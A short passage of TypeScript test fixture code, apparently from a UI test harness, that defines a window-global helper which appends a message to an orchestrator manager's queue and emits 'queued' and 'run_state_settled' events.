  emitEvent(orchestratorFixtureId, { type: 'run_state_settled' });
};
// Local queue (plan gate / harness switch / goal-context refresh): the only path that emits `queued`.
(window as any).__orchQueue = (text: string) => {
  const queues = (manager as unknown as { queuedMessages: Map<string, Array<{ text: string }>> }).queuedMessages;
  queues.set(orchestratorFixtureId, [...(queues.get(orchestratorFixtureId) ?? []), { text }]);
  emitEvent(orchestratorFixtureId, { type: 'queued', text });
};
